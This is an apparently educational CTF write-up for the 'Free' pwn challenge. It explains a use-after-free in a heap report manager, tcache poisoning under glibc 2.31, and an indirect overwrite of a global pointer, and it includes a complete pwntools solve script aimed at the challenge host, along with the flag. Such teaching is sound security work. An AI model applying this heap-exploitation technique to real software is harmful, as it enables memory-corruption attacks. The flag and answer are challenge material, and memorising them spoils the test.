# Free Challenge · Pwn · 300 pts

> **Archive Writeup** — detailed/educational (Markdown only; no `.tex`/`.pdf`, ADR-0003).

**Flag:** `boroCTF{free_yourself_into_tcache}`

## Challenge

> This challenge is pretty free!
>
> Do not trust him - Franklin

Remote: `nc k7Xm2pQw9R.boroctf.com:62831`

Handout: `free.zip` containing `filer` (x86-64 ELF), `libc.so.6` (glibc 2.31 / Ubuntu 20.04), and `ld-linux-x86-64.so.2`.

## Recon

Binary properties (`checksec filer`):
- Architecture: x86-64
- PIE: **disabled** (base address fixed at `0x400000`)
- RELRO: **Partial**
- Stack canary: present
- NX: enabled

Because PIE is off, every global variable has a fixed, known address — no leak needed for the exploit.

The binary implements a "report" manager with four menu options:

1. **New report** — allocates a `report_t` struct on the heap (24 bytes → `0x20` tcache bin) storing `{char title[8]; char* file_data; u32 size}`, then allocates a second heap buffer for the file contents.
2. **Read report** — prints `report->title` and `puts(report->file_data)`.
3. **Edit report** — overwrites the existing `title` (via `fgets`) and `file_data` buffer (via `fgets`).
4. **Close report (Lock away)** — frees both buffers, but **never sets the global `report` pointer to NULL**.

There is a conspicuous global at `0x404090`:

```c
target_t target = { "flag!!!", <flag string pointer>, 64 };
```

The `file_data` field of `target` points to the flag string on the heap, and it is never written after initialisation.

The global `report` pointer lives at `0x4040c0`.

## Vulnerability / Key Insight

**Use-After-Free (UAF) enabling tcache poisoning.**

`close_report()` calls `free(report)` but never does `report = NULL`. Immediately after the free, the dangling pointer `report` still points to the freed `0x20` chunk now sitting in the tcache freelist. Menu option 3 (edit) reads through `report` without any validity check — so `fgets` into `report->title` writes directly into the freed chunk, which in glibc's tcache layout starts with the **forward pointer (`fd`)** field.

This is the classic tcache poison setup:

1. Allocate a chunk and free it → it lands in `tcache[0x20]`.
2. Through the dangling pointer, overwrite the `fd` field with any target address.
3. Allocate twice more from the same size class — first pop returns the original chunk; the second pop returns your injected address as a usable chunk.

**Why not allocate directly onto `target` (0x404090)?**

A naïve approach would poison `fd = &target` so the report struct itself lands there. This fails because glibc 2.31's `tcache_get` zeroes the "key" field at `chunk+8` on allocation. Since `report_t.file_data` is at offset 8, landing the struct on `target` would overwrite `target.file_data` with zero — destroying the flag pointer. This was confirmed both via libc disassembly and dynamic testing.

**The actual trick — indirect pointer overwrite:**

Instead, we poison so that a *`file_data`* allocation (the second malloc inside "New report") returns `&report` (the global pointer variable at `0x4040c0`). The `edit_prompts` call then writes up to 8 bytes into `report->file_data` — which now equals `&report` — so `fgets` overwrites the **global `report` pointer** itself with `&target` (`0x404090`). Since `target.title` and `target.file_data` are at offsets 0 and 8 respectively, and `tcache_get` only zeroes offset 8 of the newly allocated `0x4040c0` chunk (which is `0x4040c8`, harmless `.bss`), the `target` struct is entirely preserved.

After this redirection, "Read report" calls `printf(report->title)` → prints `"flag!!!"` and `puts(report->file_data)` → prints the flag.

## Exploitation

### Step-by-step

**Setup:** patch the binary's interpreter and rpath to use the provided glibc 2.31:

```sh
patchelf --set-interpreter ./ld-linux-x86-64.so.2 --set-rpath . filer
# -> filer_patched
```

The remote Dockerfile preloads `unbuffer.so` (sets stdio to fully unbuffered) so prompts flush immediately. For local parity, compile a tiny `unbuffer.so`:

```c
// unbuffer.c
#define _GNU_SOURCE
#include <stdio.h>
void __attribute__((constructor)) _init(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    setvbuf(stdin,  NULL, _IONBF, 0);
}
```

```sh
gcc -shared -fPIC -o unbuffer.so unbuffer.c
```

**Fixed addresses (No-PIE):**

| Symbol | Address |
|---|---|
| `&target` | `0x404090` |
| `&report` (the global pointer) | `0x4040c0` |

**Exploit chain:**

1. **Allocate** report A: `make("AA", 24, "D")` — creates a `0x20` report struct at some heap address $H$ and a `0x20` file_data buffer.
2. **Free** the report: `close()` — puts the report struct into `tcache[0x20]`; `report` still holds $H$.
3. **UAF write**: `edit(p64(GLOBAL_REPORT)[:3], 24, "BBBB")` — `fgets` into the freed chunk writes `\xc0\x40\x40` at offset 0, setting `tcache[0x20].fd = 0x4040c0`. (Three bytes suffice; the high 5 bytes are already zero in a user-space address.)
4. **Allocate** report B: `make("TT", 24, p64(TARGET))`:
   - First `malloc(0x20)` pops $H$ (the original freed chunk) → becomes the new report struct (at the same address); `report` is set to $H$.
   - Second `malloc(0x20)` pops the poisoned entry `0x4040c0` → this chunk is used as `report->file_data`.
   - `fgets` writes `p64(0x404090)` = `\x90\x40\x40\x00\x00\x00\x00\x00` into address `0x4040c0`, which is exactly the global `report` pointer → **`report = &target`**.
5. **Read** the report: `menu(2)` — binary now reads through `&target`:
   - `printf(report->title)` = `printf("flag!!!")` → prints `"flag!!!"`.
   - `puts(report->file_data)` = `puts(target.file_data)` → prints the flag (never corrupted).

### Final solve script

```python
#!/usr/bin/env python3
# Free Challenge (BoroCTF) - UAF tcache poison -> overwrite global `report` pointer -> read target (flag)
from pwn import *
import sys, os

context.arch = 'amd64'
context.log_level = 'info'

GLOBAL_REPORT = 0x4040c0   # `report` global (where malloc must land)
TARGET        = 0x404090   # `target` struct (title="flag!!!", file_data=flag)

REMOTE = '--remote' in sys.argv
if REMOTE:
    p = remote('k7Xm2pQw9R.boroctf.com', 62831)
else:
    env = {}
    if os.path.exists('./unbuffer.so'):
        env['LD_PRELOAD'] = os.path.abspath('./unbuffer.so')
    p = process('./filer_patched', env=env)

def menu(c):
    p.recvuntil(b'[4] - Lock away your report')
    p.recvuntil(b'\n')
    p.sendline(str(c).encode())

def edit_prompts(title, size, data):
    p.recvuntil(b'Title (7 chars): ')
    p.send(title + b'\n')
    p.recvuntil(b'What is the size of the report? ')
    p.sendline(str(size).encode())
    p.recvuntil(b'Report: ')
    p.send(data + b'\n')

def make(title, size, data):
    menu(1); edit_prompts(title, size, data)

def edit(title, size, data):
    menu(3); edit_prompts(title, size, data)

def close():
    menu(4)

# 1) make report A (report struct = 0x20 chunk, file_data = 0x20 chunk)
make(b'AA', 24, b'D')

# 2) free the report struct -> tcache[0x20]; `report` still dangles (UAF)
close()

# 3) UAF edit on the freed struct: its title overlaps the tcache fd.
#    Set fd -> &report (0x4040c0). (low bytes; high bytes already 0)
edit(p64(GLOBAL_REPORT)[:3], 24, b'BBBB')

# 4) make report B: report = malloc(0x20) pops the freed struct back,
#    then file_data = malloc(0x20) pops 0x4040c0 (the global `report` var).
#    fgets writes our 8 bytes there -> global report = &target.
make(b'TT', 24, p64(TARGET))

# 5) read_report -> prints target.title + target.file_data (the flag).
menu(2)
p.recvuntil(b"'flag!!!':\n")
flag = p.recvline().strip()
log.success('FLAG: %s' % flag.decode(errors='replace'))
print(flag.decode(errors='replace'))
```

Run locally: `python3 solve.py`
Run against remote: `python3 solve.py --remote`

## Flag & Lesson

```
boroCTF{free_yourself_into_tcache}
```

**Why it worked:** A UAF is exploitable even without a write primitive that targets arbitrary addresses — as long as you can write into the freed chunk before reallocating it, you can redirect tcache's freelist pointer (`fd`) to any address. The subsequent double allocation delivers that address as a usable heap pointer, granting write-what-where to any location.

**Key nuance for glibc 2.31:** `tcache_get` zeroes `chunk+8` (the "key" field) on every allocation, which coincides with the first pointer field of a struct — allocating a struct *directly* onto a sensitive struct can corrupt a critical field. Route the allocation onto a **pointer-to-a-pointer** instead (here, `&report`), so only the pointer slot itself is clobbered (with your intended value), and the underlying data remains intact.

**General takeaway:** when reversing a heap challenge, immediately flag any `free()` without a following `ptr = NULL` — that's a UAF waiting to be exploited. In No-PIE binaries, no heap leak is needed; fixed global addresses can be used directly as tcache poison targets.
